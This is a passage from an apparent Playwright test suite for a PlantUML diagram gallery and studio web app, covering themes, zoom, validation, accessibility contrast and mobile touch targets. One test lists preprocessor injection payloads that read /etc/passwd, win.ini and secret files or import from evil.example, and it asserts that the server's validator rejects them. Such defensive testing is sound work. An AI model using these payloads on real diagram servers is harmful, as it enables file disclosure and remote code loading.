          const cvZoomH = Math.round(document.querySelector('.canvas-toolbar .zoom-cluster').getBoundingClientRect().height);
          const gutterCs = getComputedStyle(document.getElementById('codeGutter'));
          const preCs = getComputedStyle(document.getElementById('codeHighlightPre'));
          const taCs = getComputedStyle(document.getElementById('codeRawTextarea'));
          return {
            edSegH, edBtnH, cvSegH, cvZoomH,
            gutterLh: gutterCs.lineHeight, preLh: preCs.lineHeight, taLh: taCs.lineHeight,
            preFs: preCs.fontSize, taFs: taCs.fontSize,
          };
        }"""
    )
    assert studio_metrics["edSegH"] == 28 and studio_metrics["edBtnH"] == 28
    assert studio_metrics["cvSegH"] == 28 and studio_metrics["cvZoomH"] == 28
    assert studio_metrics["gutterLh"] == "20px" and studio_metrics["preLh"] == "20px" and studio_metrics["taLh"] == "20px"
    assert studio_metrics["preFs"] == "12px" and studio_metrics["taFs"] == "12px"

    orig_code = page.input_value("#codeRawTextarea")
    page.fill("#codeRawTextarea", orig_code + "\n# micro-dot-check")
    page.click("#btnStudioSwitcher")
    page.wait_for_selector("#studioSwitcherPopover.open")
    active_thumb = page.locator("#studioFilmstrip .strip-thumb.active")
    assert active_thumb.locator(".strip-dirty-dot").count() == 1
    assert "●" not in active_thumb.locator(".strip-name").inner_text()
    page.keyboard.press("Escape")
    page.click("#btnRevertCode")
    page.click("#btnStudioSwitcher")
    assert page.locator("#studioFilmstrip .strip-thumb.active .strip-dirty-dot").count() == 0
    page.keyboard.press("Escape")

    page.set_viewport_size({"width": 390, "height": 844})
    page.click("#btnOpenCreate")
    page.wait_for_selector("#createModal.open")
    submit_box = page.locator("#btnSubmitCreate").bounding_box()
    assert submit_box is not None and submit_box["y"] + submit_box["height"] <= 844
    page.click("#btnCancelCreate")


def test_17_svg_beautifier_boutique_themes_and_studio_switcher(page: Page) -> None:
    """Verify Linear/Figma SVG beautification across all 23 plates and live 6-theme switching in Studio."""
    all_svgs = sorted((ROOT_DIR / "output" / "all").glob("*.svg"))
    assert len(all_svgs) == 23
    for svg_f in all_svgs:
        raw = svg_f.read_text(encoding="utf-8")
        assert 'data-ap-beautified="1"' in raw, f"Missing beautifier marker in {svg_f.name}"
        assert 'id="ap-card-shadow"' in raw, f"Missing soft shadow filter in {svg_f.name}"
        assert "#DC143C" not in raw and "#8959A8" not in raw and "FangSong" not in raw, (
            f"Legacy clashing style remained in {svg_f.name}"
        )

    rag_svg = (ROOT_DIR / "output" / "all" / "km_zerotrust_rag.svg").read_text(encoding="utf-8")
    assert "ap-zone-box" in rag_svg, "Expected architectural zone styling on component clusters"

    page.click("#btnOpenCreate")
    page.wait_for_selector("#createModal.open")
    theme_opts = page.locator("#newTheme option").evaluate_all("els => els.map(e => e.value)")
    assert theme_opts == [
        "classic_ivory",
        "nord_light",
        "tech_slate",
        "vermilion_paper",
        "linear_indigo",
        "emerald_mint",
        "amethyst_dark",
        "tokyo_night",
    ]
    page.click("#btnCancelCreate")

    page.click("#navViewStudio")
    page.wait_for_function("document.getElementById('codeRawTextarea').value.length > 20")
    assert page.locator("#studioThemeSelect").is_visible()

    # Clone current model, switch across boutique themes live, verify render, and delete cleanly
    page.click("#btnStudioClone")
    try:
        page.wait_for_function(
            "document.getElementById('sbCountAll').textContent.trim() === '24' && "
            "!document.getElementById('btnStudioClone').disabled && "
            "document.getElementById('edPathText').textContent.includes('_copy') && "
            "document.getElementById('codeRawTextarea').value.includes('_copy')",
            timeout=60000,
        )

        page.select_option("#studioThemeSelect", "linear_indigo")
        page.wait_for_function("document.getElementById('lblBoardPrimary').textContent.includes('星云靛蓝')", timeout=45000)
        assert "theme: linear_indigo" in page.input_value("#codeRawTextarea")

        page.select_option("#studioThemeSelect", "amethyst_dark")
        page.wait_for_function("document.getElementById('lblBoardPrimary').textContent.includes('暗夜紫晶')", timeout=45000)
        assert "theme: amethyst_dark" in page.input_value("#codeRawTextarea")
        assert "dark" in (page.locator("#paneBoardPrimary").get_attribute("class") or "")
    finally:
        if page.locator("#sbCountAll").inner_text().strip() == "24":
            page.click("#btnStudioDelete")
            page.click("#btnStudioDelete")
            page.wait_for_function("document.getElementById('sbCountAll').textContent.includes('23')", timeout=30000)


def test_18_lossless_vector_zoom_in_gallery_and_studio(page: Page) -> None:
    """Verify zooming in Gallery Lightbox and Studio resizes actual SVG layout box (transform:none, will-change:auto) for crisp vector re-rasterization instead of 1x GPU bitmap upscaling."""
    # 1. Gallery Fullscreen Lightbox (#qlModal -> #qlImg)
    page.locator("#assetGrid .asset-card").first.locator(".ac-canvas").click()
    page.wait_for_selector("#qlModal.open")
    page.wait_for_function("document.getElementById('qlImg').classList.contains('vector-sized')")

    ql_100 = page.evaluate(
        """() => {
          const img = document.getElementById('qlImg');
          const cs = getComputedStyle(img);
          return {
            w: img.offsetWidth,
            h: img.offsetHeight,
            natRatio: img.naturalWidth / img.naturalHeight,
            transform: cs.transform,
            willChange: cs.willChange,
          };
        }"""
    )
    assert ql_100["transform"] == "none"
    assert ql_100["willChange"] == "auto"

    for _ in range(8):
        page.click("#qlZoomIn")
    page.wait_for_timeout(240)

    ql_300 = page.evaluate(
        """() => {
          const img = document.getElementById('qlImg');
          const cs = getComputedStyle(img);
          return {
            w: img.offsetWidth,
            h: img.offsetHeight,
            boxRatio: img.offsetWidth / img.offsetHeight,
            transform: cs.transform,
            willChange: cs.willChange,
          };
        }"""
    )
    assert page.locator("#qlZoomText").inner_text().strip() == "300%"
    assert ql_300["transform"] == "none"
    assert ql_300["willChange"] == "auto"
    assert abs(ql_300["w"] / ql_100["w"] - 3.0) < 0.03
    assert abs(ql_300["boxRatio"] - ql_100["natRatio"]) < 0.02
    page.keyboard.press("Escape")
    page.wait_for_function("!document.getElementById('qlModal').classList.contains('open')")

    # 2. Studio Preview Canvas (#paneStudio -> #imgBoardPrimary)
    page.click("#navViewStudio")
    page.wait_for_function("document.getElementById('imgBoardPrimary').classList.contains('vector-sized')")

    st_100 = page.evaluate(
        """() => {
          const img = document.getElementById('imgBoardPrimary');
          const cs = getComputedStyle(img);
          return {
            w: img.offsetWidth,
            h: img.offsetHeight,
            natRatio: img.naturalWidth / img.naturalHeight,
            transform: cs.transform,
            willChange: cs.willChange,
          };
        }"""
    )
    assert st_100["transform"] == "none"
    assert st_100["willChange"] == "auto"

    for _ in range(8):
        page.click("#stZoomIn")
    page.wait_for_timeout(240)

    st_300 = page.evaluate(
        """() => {
          const img = document.getElementById('imgBoardPrimary');
          const cs = getComputedStyle(img);
          return {
            w: img.offsetWidth,
            h: img.offsetHeight,
            boxRatio: img.offsetWidth / img.offsetHeight,
            transform: cs.transform,
            willChange: cs.willChange,
          };
        }"""
    )
    assert page.locator("#stZoomPct").inner_text().strip() == "300%"
    assert st_300["transform"] == "none"
    assert st_300["willChange"] == "auto"
    assert abs(st_300["w"] / st_100["w"] - 3.0) < 0.03
    assert abs(st_300["boxRatio"] - st_100["natRatio"]) < 0.02


def test_19_native_puml_validation_layout_and_semantic_fidelity(page: Page) -> None:
    """Verify frameless native PUML diagrams validate, map exact error lines, optimize layout, and preserve full PlantUML semantics."""
    # Verify sequence3 SVG preserves all 3 alt/else branches without lossy JSONL truncation
    seq3_svg = (ROOT_DIR / "output" / "sequences_diagrams" / "sequence3_sequences.svg").read_text(encoding="utf-8")
    assert "some kind of failure" in seq3_svg
    assert "Another type of failure" in seq3_svg

    page.click("#navViewStudio")
    _select_studio_asset(page, "(activity2)")
    page.wait_for_function("document.getElementById('edPathText').textContent.includes('activity2.puml')")

    # 1. Unmodified frameless native PUML passes precheck cleanly
    page.click("#btnValidateCode")
    page.wait_for_function("document.getElementById('diagText').textContent.includes('预检全部通过')", timeout=15000)

    # 2. Syntax error on line 4 of frameless native PUML highlights exact line 4 (offset-adjusted)
    orig = page.input_value("#codeRawTextarea")
    lines = orig.split("\n")
    broken = "\n".join([*lines[:3], "BROKEN_NATIVE_SYNTAX ???", *lines[3:]])
    page.fill("#codeRawTextarea", broken)
    page.click("#btnValidateCode")
    page.wait_for_selector("#diagBar.error", timeout=15000)
    err_gutter = page.locator("#codeGutter .gutter-ln.err")
    assert err_gutter.count() == 1
    assert int(err_gutter.get_attribute("data-ln") or "0") == 4
    page.click("#btnRevertCode")

    # 3. Smart layout optimizer works on frameless native PUML
    page.click("#btnOptimizeLayout")
    page.wait_for_function(
        "document.getElementById('codeRawTextarea').value.includes('skinparam linetype')",
        timeout=10000,
    )
    assert "skinparam linetype" in page.input_value("#codeRawTextarea")
    page.click("#btnRevertCode")


def test_20_full_23_card_dark_mode_vector_parity_boutique_theme_and_json_guard(page: Page) -> None:
    """Verify all 23 cards render dark tech_slate SVGs in Dark Mode, Lightbox preserves boutique themes, JSON validate doesn't pollute PUML tab, and Create modal syncs all 6 themes."""
    page.click("#btnToggleTheme")
    dark_check = page.evaluate(
        """() => {
          const cards = Array.from(document.querySelectorAll('#assetGrid .asset-card'));
          return {
            total: cards.length,
            darkCanvasCount: cards.filter(c => c.querySelector('.ac-canvas.dark')).length,
            darkSvgCount: cards.filter(c => {
              const src = c.querySelector('img')?.getAttribute('src') || '';
              return src.includes('.tech_slate.svg') || src.includes('km_');
            }).length,
            nonTechSlateUrls: cards.map(c => c.querySelector('img')?.getAttribute('src') || '').filter(s => !s.includes('tech_slate.svg')),
          };
        }"""
    )
    assert dark_check["total"] == 23
    assert dark_check["darkCanvasCount"] == 23
    assert dark_check["nonTechSlateUrls"] == [], f"Expected all 23 cards to use tech_slate.svg in Dark Mode, got: {dark_check['nonTechSlateUrls']}"
    page.click("#btnToggleTheme")

    # Default theme (classic_ivory / templates/style.puml) is preserved across all 23 cards and in Lightbox (#qlModal)
    assert page.locator("#assetGrid .asset-card .ac-canvas.ivory").count() == 23
    prop_card = page.locator('#assetGrid .asset-card[data-uid="models:km_sequence_propagation"]')
    prop_card.locator(".ac-canvas").click()
    page.wait_for_selector("#qlModal.open")
    ql_src_initial = page.locator("#qlImg").get_attribute("src") or ""
    assert "km_sequence_propagation.svg" in ql_src_initial and "nord_light" not in ql_src_initial
    assert "暖纸象牙" in page.locator("#qlFlipBg").inner_text()
    page.click("#qlFlipBg")
    assert "tech_slate.svg" in (page.locator("#qlImg").get_attribute("src") or "")
    page.click("#qlFlipBg")
    assert "km_sequence_propagation.svg" in (page.locator("#qlImg").get_attribute("src") or "")
    page.keyboard.press("Escape")
    page.wait_for_function("!document.getElementById('qlModal').classList.contains('open')")

    # Create Modal syncs themes when typed in both PlantUML (!include) and YAML (theme:)
    page.click("#btnOpenCreate")
    page.wait_for_selector("#createModal.open")
    cur_puml = page.input_value("#newYaml")
    page.fill(
        "#newYaml",
        cur_puml.replace("!include templates/style.puml", "!include templates/themes/amethyst_dark.puml"),
    )
    assert page.input_value("#newTheme") == "amethyst_dark"
    page.click("#newFmtYaml")
    cur_yaml = page.input_value("#newYaml")
    page.fill("#newYaml", cur_yaml.replace("theme: amethyst_dark", "theme: linear_indigo"))
    assert page.input_value("#newTheme") == "linear_indigo"
    page.click("#btnCancelCreate")

    # json_complex YAML validation does NOT overwrite Smetana PUML tab or leak absolute paths
    page.click("#navViewStudio")
    _select_studio_asset(page, "json_complex")
    page.wait_for_function("document.getElementById('edPathText').textContent.includes('data/json/json.yaml')")
    page.click("#btnValidateCode")
    page.wait_for_function("document.getElementById('diagText').textContent.includes('预检全部通过')", timeout=15000)
    assert page.locator("#btnRevertCode").is_hidden()
    page.click("#tabPuml")
    puml_val = page.input_value("#codeRawTextarea")
    assert "KW_ENUMERATE_TYPE" in puml_val
    assert "C:/" not in puml_val and "Users/" not in puml_val


def test_21_mobile_390px_zero_toolbar_clipping_and_36px_touch_targets(page: Page) -> None:
    """Verify 390x844 mobile viewport has zero clipped category tabs, zero clipped Studio editor tools, and >= 36px touch targets."""
    page.set_viewport_size({"width": 390, "height": 844})

    cat_bounds = page.evaluate(
        """() => Array.from(document.querySelectorAll('#catTabs .cat-tab')).map(el => {
          const r = el.getBoundingClientRect();
          return { text: el.textContent.trim(), left: r.left, right: r.right, h: Math.round(r.height) };
        })"""
    )
    assert len(cat_bounds) == 7
    for cb in cat_bounds:
        assert cb["left"] >= 0 and cb["right"] <= 390.5, f"Category tab clipped on 390px: {cb}"
        assert cb["h"] >= 36, f"Category tab < 36px touch height: {cb}"

    gallery_heights = page.evaluate(
        """() => ['#optLayoutGrid', '#optLayoutTable', '#searchInput', '#modalitySelect', '#fltDualOnly'].map(sel => ({
          sel, h: Math.round(document.querySelector(sel).getBoundingClientRect().height)
        }))"""
    )
    for gh in gallery_heights:
        assert gh["h"] >= 36, f"Mobile gallery control < 36px: {gh}"

    page.click("#navViewStudio")
    _select_studio_asset(page, "json_complex")
    page.wait_for_function("document.getElementById('edPathText').textContent.includes('data/json/json.yaml')")

    canvas_heights = page.evaluate(
        """() => ['#mobTabCanvas', '#mobTabCode', '#stModeSingle', '#stZoomIn', '#stExportPng', '#stDownloadSvg'].map(sel => ({
          sel, h: Math.round(document.querySelector(sel).getBoundingClientRect().height)
        }))"""
    )
    for ch in canvas_heights:
        assert ch["h"] >= 36, f"Mobile Studio canvas control < 36px: {ch}"

    page.click("#mobTabCode")
    editor_tool_bounds = page.evaluate(
        """() => ['#tabYaml', '#tabPuml', '#btnAutoValidate', '#btnValidateCode', '#btnCopyCode'].map(sel => {
          const r = document.querySelector(sel).getBoundingClientRect();
          return { sel, left: r.left, right: r.right, h: Math.round(r.height) };
        })"""
    )
    for eb in editor_tool_bounds:
        assert eb["left"] >= 0 and eb["right"] <= 390.5, f"Editor header control clipped on 390px: {eb}"
        assert eb["h"] >= 36, f"Editor header control < 36px: {eb}"


def test_22_adversarial_preprocessor_security_and_frameless_sandbox(page: Page) -> None:
    """Verify hardened SecurityValidator blocks !include_many, !includesub, !import, file://, %load_json, and frameless escapes."""
    payloads = [
        "!include_many ../../../etc/passwd\nAlice -> Bob: hi",
        "@startuml\n!includesub ../../outside.puml!PART\nAlice -> Bob: hi\n@enduml",
        "@startuml\n!import https://evil.example/lib.zip\nAlice -> Bob: hi\n@enduml",
        "@startuml\n!include file:///C:/Windows/win.ini\nAlice -> Bob: hi\n@enduml",
        "@startuml\n!$data = %load_json('../../secret.json')\nAlice -> Bob: hi\n@enduml",
    ]
    results = page.evaluate(
        """async (cases) => {
          const out = [];
          for (const c of cases) {
            const r = await fetch('/api/validate', {
              method: 'POST',
              headers: { 'Content-Type': 'application/json' },
              body: JSON.stringify({ kind: 'puml', category: 'sequences', content: c })
            });
            out.push(await r.json());
          }
          return out;
        }""",
        payloads,
    )
    for idx, res in enumerate(results):
        assert res["valid"] is False and res["security_ok"] is False, (
            f"Adversarial payload #{idx} was not blocked by SecurityValidator: {res}"
        )


def test_23_design_tokens_contract_wcag_boundaries_and_keyboard_a11y(page: Page) -> None:
    """Verify 3-tier design-tokens.json sync with live CSS, WCAG 1.4.11 >=3.0:1 control borders, >=4.5:1 placeholders & dark pan-hint, WAI-ARIA tablist arrow keys, and keyboard card activation."""
    import json

    tokens_path = ROOT_DIR / "design-tokens.json"
    assert tokens_path.is_file(), "Missing machine-readable design-tokens.json"
    assert (ROOT_DIR / "DESIGN.md").is_file(), "Missing DESIGN.md contract"
    tokens_doc = json.loads(tokens_path.read_text(encoding="utf-8"))

    def _resolve_ref(expr: str) -> str:
        val = expr.strip()
        if val.startswith("{") and val.endswith("}"):
            node = tokens_doc
            for part in val[1:-1].split("."):
                node = node[part]
            return str(node["$value"]).upper()
        return val.upper()

    for mode in ("light", "dark"):
        if mode == "dark":
            page.click("#btnToggleTheme")
        live_tokens = page.evaluate(
            """(keys) => {
              const cs = getComputedStyle(document.documentElement);
              const out = {};
              for (const k of keys) out[k] = cs.getPropertyValue(k).trim().toUpperCase();
              return out;
            }""",
            list(tokens_doc["semantic"][mode].keys()),
        )
        for token_name, ref_expr in tokens_doc["semantic"][mode].items():
            expected = _resolve_ref(ref_expr)
            assert live_tokens[token_name] == expected, (
                f"Token drift in {mode} mode for {token_name}: CSS={live_tokens[token_name]} vs JSON={expected}"
            )

        a11y_ratios = page.evaluate(
            """() => {
              function parseColor(c) {
                c = c.trim();
                if (c.startsWith('#')) {
                  let h = c.slice(1);
                  if (h.length === 3) h = h.split('').map(x => x + x).join('');
                  return [parseInt(h.slice(0,2),16), parseInt(h.slice(2,4),16), parseInt(h.slice(4,6),16), 1];
                }
                const m = c.match(/rgba?\\((\\d+),\\s*(\\d+),\\s*(\\d+)(?:,\\s*([\\d.]+))?\\)/);
                return m ? [+m[1], +m[2], +m[3], m[4] !== undefined ? +m[4] : 1] : [0,0,0,1];
              }
              function blend(fg, bg) {
                const a = fg[3];
                return [
                  Math.round(fg[0] * a + bg[0] * (1 - a)),
                  Math.round(fg[1] * a + bg[1] * (1 - a)),
                  Math.round(fg[2] * a + bg[2] * (1 - a)),
                ];
              }
              function lum(rgb) {
                const a = rgb.slice(0,3).map(v => {
                  v /= 255;
                  return v <= 0.03928 ? v / 12.92 : Math.pow((v + 0.055) / 1.055, 2.4);
                });
                return 0.2126 * a[0] + 0.7152 * a[1] + 0.0722 * a[2];
              }
              function cr(c1, c2) {
                const l1 = lum(c1), l2 = lum(c2);
                return (Math.max(l1, l2) + 0.05) / (Math.min(l1, l2) + 0.05);
              }
              const cs = getComputedStyle(document.documentElement);
              const bgApp = parseColor(cs.getPropertyValue('--bg-app'));
              const bgSurf = parseColor(cs.getPropertyValue('--bg-surface'));
              const bgElev = parseColor(cs.getPropertyValue('--bg-elevated'));
              const bCtrl = parseColor(cs.getPropertyValue('--border-control'));
              const fgMuted = parseColor(cs.getPropertyValue('--fg-muted'));
              return {
                ctrl_on_surf: cr(bCtrl, bgSurf),
                ctrl_on_app: cr(bCtrl, bgApp),
                ctrl_on_elev: cr(bCtrl, bgElev),
                placeholder_on_app: cr(fgMuted, bgApp),
                placeholder_on_surf: cr(fgMuted, bgSurf),
              };
            }"""
        )
        assert a11y_ratios["ctrl_on_surf"] >= 3.0 and a11y_ratios["ctrl_on_app"] >= 3.0 and a11y_ratios["ctrl_on_elev"] >= 3.0, (
            f"WCAG 1.4.11 control border contrast < 3.0 in {mode}: {a11y_ratios}"
        )
        assert a11y_ratios["placeholder_on_app"] >= 4.5 and a11y_ratios["placeholder_on_surf"] >= 4.5, (
            f"Placeholder contrast < 4.5 in {mode}: {a11y_ratios}"
        )

    # Verify Dark Mode Lightbox .ql-pan-hint remains > 4.5:1 even over pure white (#FFFFFF) SVG content
    page.locator("#assetGrid .asset-card").first.locator(".ac-canvas").click()
    page.wait_for_selector("#qlModal.open")
    pan_hint_cr = page.evaluate(
        """() => {
          const hint = document.getElementById('qlPanHint');
          const cs = getComputedStyle(hint);
          const mBg = cs.backgroundColor.match(/rgba?\\((\\d+),\\s*(\\d+),\\s*(\\d+)(?:,\\s*([\\d.]+))?\\)/);
          const mFg = cs.color.match(/rgba?\\((\\d+),\\s*(\\d+),\\s*(\\d+)/);
          const a = mBg[4] !== undefined ? +mBg[4] : 1;
          const overWhite = [
            Math.round(+mBg[1] * a + 255 * (1 - a)),
            Math.round(+mBg[2] * a + 255 * (1 - a)),
            Math.round(+mBg[3] * a + 255 * (1 - a)),
          ];
          const lum = (rgb) => {
            const x = rgb.map(v => { v /= 255; return v <= 0.03928 ? v / 12.92 : Math.pow((v + 0.055) / 1.055, 2.4); });
            return 0.2126 * x[0] + 0.7152 * x[1] + 0.0722 * x[2];
          };
          const l1 = lum([+mFg[1], +mFg[2], +mFg[3]]), l2 = lum(overWhite);
          return (Math.max(l1, l2) + 0.05) / (Math.min(l1, l2) + 0.05);
        }"""
    )
    assert pan_hint_cr >= 7.0, f"Dark mode Lightbox pan hint contrast over bright SVG too low: {pan_hint_cr:.2f}"
    page.keyboard.press("Escape")
    page.wait_for_function("!document.getElementById('qlModal').classList.contains('open')")
    page.click("#btnToggleTheme")

    # Verify WAI-ARIA tablist ArrowRight / Home keyboard navigation
    first_tab = page.locator('#catTabs [role="tab"]').first
    first_tab.focus()
    page.keyboard.press("ArrowRight")
    assert page.locator('#catTabs [role="tab"]').nth(1).get_attribute("aria-selected") == "true"
    page.keyboard.press("Home")
    assert first_tab.get_attribute("aria-selected") == "true"

    # Verify keyboard focus & Enter activation on .asset-card
    first_card = page.locator("#assetGrid .asset-card").first
    assert first_card.get_attribute("tabindex") == "0"
    first_card.focus()
    page.keyboard.press("Enter")
    page.wait_for_selector("#qlModal.open")
    page.keyboard.press("Escape")
    page.wait_for_function("!document.getElementById('qlModal').classList.contains('open')")


def test_24_mobile_lightbox_popover_bounds_and_full_touch_targets(page: Page) -> None:
    """Verify 390x844 and 768x1024 responsive parity: >=36x36 Lightbox close & export menu, non-occluding quick bar, clamped Studio switcher popover, and >=36px touch targets across popovers/modals."""
    for vp_w, vp_h in [(768, 1024), (390, 844)]:
        page.set_viewport_size({"width": vp_w, "height": vp_h})

        # 1. Gallery quick bar is static (zero occlusion over diagram img) & Sort select is visible >=36px
        card_check = page.evaluate(
            """() => {
              const card = document.querySelector('#assetGrid .asset-card');
              const imgR = card.querySelector('.ac-canvas img').getBoundingClientRect();
              const qbR = card.querySelector('.ac-quick-bar').getBoundingClientRect();
              const sortR = document.getElementById('sortSelect').getBoundingClientRect();
              const themeBtnR = document.getElementById('btnToggleTheme').getBoundingClientRect();
              const buildBtn = document.getElementById('btnOpenBuild');
              return {
                qbStaticNoOverlap: qbR.bottom <= imgR.top + 1,
                sortH: Math.round(sortR.height),
                sortVisible: sortR.width > 40,
                themeW: Math.round(themeBtnR.width),
                themeH: Math.round(themeBtnR.height),
                buildAria: buildBtn.getAttribute('aria-label') || '',
              };
            }"""
        )
        assert card_check["qbStaticNoOverlap"] is True, f"Quick bar overlaps thumbnail at {vp_w}px: {card_check}"
        assert card_check["sortVisible"] and card_check["sortH"] >= 36
        assert card_check["themeW"] >= 36 and card_check["themeH"] >= 36
        assert len(card_check["buildAria"]) >= 4

    # 2. 390x844 Build Popover & Terminal Drawer touch targets >= 36px
    page.click("#btnOpenBuild")
    page.wait_for_function("document.getElementById('buildPanel').classList.contains('open')")
    bp_targets = page.evaluate(
        """() => ['#btnToggleTerminal', '#btnToggleAllDirs', '#swDualSync', '#swBuildCache', '#sidebarDirList .dir-row'].map(sel => {
          const r = document.querySelector(sel).getBoundingClientRect();
          return { sel, w: Math.round(r.width), h: Math.round(r.height) };
        })"""
    )
    for t in bp_targets:
        assert t["h"] >= 36 and t["w"] >= 36, f"Build panel control < 36px on 390px: {t}"
    page.click("#btnToggleTerminal")
    term_targets = page.evaluate(
        """() => ['#btnClearTerm', '#btnCloseTerm'].map(sel => {
          const r = document.querySelector(sel).getBoundingClientRect();
          return { sel, w: Math.round(r.width), h: Math.round(r.height) };
        })"""
    )
    for t in term_targets:
        assert t["h"] >= 36 and t["w"] >= 36, f"Terminal drawer control < 36px on 390px: {t}"
    page.click("#btnCloseTerm")

    # 3. 390x844 Lightbox #qlClose >= 36x36 and Export dropdown (#btnQlMore -> #qlMoreMenu) accessible inside viewport
    page.locator("#assetGrid .asset-card").first.locator(".ac-canvas").click()
    page.wait_for_selector("#qlModal.open")
    ql_close_box = page.locator("#qlClose").bounding_box()
    assert ql_close_box is not None and round(ql_close_box["width"]) >= 36 and round(ql_close_box["height"]) >= 36, (
        f"Mobile Lightbox #qlClose crushed below 36x36: {ql_close_box}"
    )
    assert page.locator("#btnQlMore").is_visible()
    page.click("#btnQlMore")
    page.wait_for_selector("#qlMoreMenu.open")
    menu_box = page.locator("#qlMoreMenu").bounding_box()
    assert menu_box is not None and menu_box["x"] >= 0 and menu_box["x"] + menu_box["width"] <= 390.5
    assert page.locator("#qlMoreCompare").is_visible()
    page.keyboard.press("Escape")
    page.keyboard.press("Escape")
    page.wait_for_function("!document.getElementById('qlModal').classList.contains('open')")

    # 4. 390x844 Studio Switcher Popover fits strictly inside [0, 390] and Model Ops remain accessible
    page.click("#navViewStudio")
    _select_studio_asset(page, "(km_zerotrust_rag)")
    page.click("#btnStudioSwitcher")
    page.wait_for_selector("#studioSwitcherPopover.open")
    pop_box = page.locator("#studioSwitcherPopover").bounding_box()
    assert pop_box is not None and pop_box["x"] >= 0 and pop_box["x"] + pop_box["width"] <= 390.5, (
        f"Studio switcher popover overflowed 390px viewport: {pop_box}"
    )
    page.keyboard.press("Escape")
    assert page.locator("#studioThemeSelect").is_visible()
    assert page.locator("#studioLayoutSelect").is_visible()


def test_25_full_control_boundary_contrast_token_hygiene_and_aria_contracts(page: Page, live_server_url: str) -> None:
    """Verify /design-tokens.json HTTP 200, zero hardcoded hex colors outside CSS token header, >=3.0:1 control borders across all 4 surface tiers & components, >=4.5:1 dual-prompt contrast, and ARIA dialog/menu/listbox wiring."""
    import re

    # 1. /design-tokens.json is served with HTTP 200 and valid JSON schema
    tok_status = page.evaluate("async () => (await fetch('/design-tokens.json')).status")
    assert tok_status == 200

    # 2. CSS stylesheet has zero hardcoded #hex literals outside the :root / html[data-appearance] token header
    css_text = (ROOT_DIR / "web" / "static" / "styles.css").read_text(encoding="utf-8")
    marker_idx = css_text.index("html.theme-switching")
    css_rules_body = css_text[marker_idx:]
    stray_hex = re.findall(r"#[0-9a-fA-F]{3,8}\b", css_rules_body)
    assert stray_hex == [], f"Found hardcoded hex colors outside CSS token layer: {stray_hex}"

    # 3. Control boundary contrast >= 3.0:1 across all 4 surface tiers (app, surface, elevated, subtle) and actual widgets
    for mode in ("light", "dark"):
        if mode == "dark":
            page.click("#btnToggleTheme")
        metrics = page.evaluate(
            """() => {
              function parseColor(c) {
                c = c.trim();
                if (c.startsWith('#')) {
                  let h = c.slice(1);
                  if (h.length === 3) h = h.split('').map(x => x + x).join('');
                  return [parseInt(h.slice(0,2),16), parseInt(h.slice(2,4),16), parseInt(h.slice(4,6),16)];
                }
                const m = c.match(/rgba?\\((\\d+),\\s*(\\d+),\\s*(\\d+)/);
                return m ? [+m[1], +m[2], +m[3]] : [0,0,0];
              }
              function lum(rgb) {
                const a = rgb.map(v => {
                  v /= 255;
                  return v <= 0.03928 ? v / 12.92 : Math.pow((v + 0.055) / 1.055, 2.4);
                });
                return 0.2126 * a[0] + 0.7152 * a[1] + 0.0722 * a[2];
              }
              function cr(c1, c2) {
                const l1 = lum(parseColor(c1)), l2 = lum(parseColor(c2));
                return (Math.max(l1, l2) + 0.05) / (Math.min(l1, l2) + 0.05);
              }
              const cs = getComputedStyle(document.documentElement);
              const bCtrl = cs.getPropertyValue('--border-control');
              const segBorder = getComputedStyle(document.querySelector('.lib-tools .seg-group')).borderTopColor;
              const selBorder = getComputedStyle(document.getElementById('modalitySelect')).borderTopColor;
              const togBorder = getComputedStyle(document.getElementById('fltDualOnly')).borderTopColor;
              const bgApp = cs.getPropertyValue('--bg-app');
              return {
                on_app: cr(bCtrl, bgApp),
                on_surf: cr(bCtrl, cs.getPropertyValue('--bg-surface')),
                on_elev: cr(bCtrl, cs.getPropertyValue('--bg-elevated')),
                on_subtle: cr(bCtrl, cs.getPropertyValue('--bg-subtle')),
                seg_on_app: cr(segBorder, bgApp),
                sel_on_app: cr(selBorder, bgApp),
                tog_on_app: cr(togBorder, bgApp),
                lightPromptCr: cr(cs.getPropertyValue('--specimen-muted-light'), cs.getPropertyValue('--canvas-light')),
                darkPromptCr: cr(cs.getPropertyValue('--specimen-muted-dark'), cs.getPropertyValue('--canvas-dark')),
              };
            }"""
        )
        for key, ratio in metrics.items():
            threshold = 4.5 if "PromptCr" in key else 3.0
            assert ratio >= threshold, f"Contrast failed in {mode} for {key}: {ratio:.2f} < {threshold}"
    page.click("#btnToggleTheme")

    # 4. WAI-ARIA modal naming, dynamic live region, listbox controls, and Lightbox export menu keyboard navigation
    assert page.get_attribute("#createModal", "aria-labelledby") == "createModalTitle"
    assert page.get_attribute("#btnStudioSwitcher", "aria-controls") == "studioFilmstrip"
    assert page.get_attribute("#studioFilmstrip", "role") == "listbox"

    page.click("#btnOpenCreate")
    page.wait_for_selector("#createModal.open")
    page.click("#btnValidateCreate")
    page.wait_for_function("!document.getElementById('createErrorBox').classList.contains('hidden')", timeout=15000)
    assert page.get_attribute("#createErrorBox", "role") == "status"
    assert page.get_attribute("#createErrorBox", "aria-live") == "polite"
    page.fill("#newYaml", "@startuml\nBROKEN_PUML_SYNTAX_TOKEN ???\n@enduml")
    page.click("#btnValidateCreate")
    page.wait_for_function("document.getElementById('createErrorBox').getAttribute('role') === 'alert'", timeout=15000)
    assert page.get_attribute("#createErrorBox", "aria-live") == "assertive"
    page.click("#btnCancelCreate")

    # Lightbox #qlMoreMenu focuses first menuitem on open and cycles via ArrowDown / ArrowUp
    page.locator("#assetGrid .asset-card").first.locator(".ac-canvas").click()
    page.wait_for_selector("#qlModal.open")
    page.click("#btnQlMore")
    page.wait_for_selector("#qlMoreMenu.open")
    page.wait_for_function("document.activeElement && document.activeElement.id === 'qlDownloadSvg'")
    page.keyboard.press("ArrowDown")
    assert page.evaluate("document.activeElement && document.activeElement.id") == "qlDownloadPng"
    page.keyboard.press("End")
    assert page.evaluate("document.activeElement && document.activeElement.id") == "qlMoreCompare"
    page.keyboard.press("Escape")
    assert not page.evaluate("document.getElementById('qlMoreMenu').classList.contains('open')")
    assert page.evaluate("document.activeElement && document.activeElement.id") == "btnQlMore"
    page.keyboard.press("Escape")


def test_26_static_host_zero_false_affordances_and_exhaustive_touch_targets(
    browser_instance: Browser, tmp_path: Path
) -> None:
    """Build real _site/ static bundle, serve over plain HTTP, verify 0 HTTP 404s, 0 JVM false affordances across Library/Compare/Studio, and >=36px touch targets + readable mobile table width."""
    import subprocess
    from functools import partial
    from http.server import SimpleHTTPRequestHandler, ThreadingHTTPServer

    site_dir = tmp_path / "_site"
    subprocess.run(
        [sys.executable, str(ROOT_DIR / "scripts" / "build_pages.py"), "--out", str(site_dir)],
        check=True,
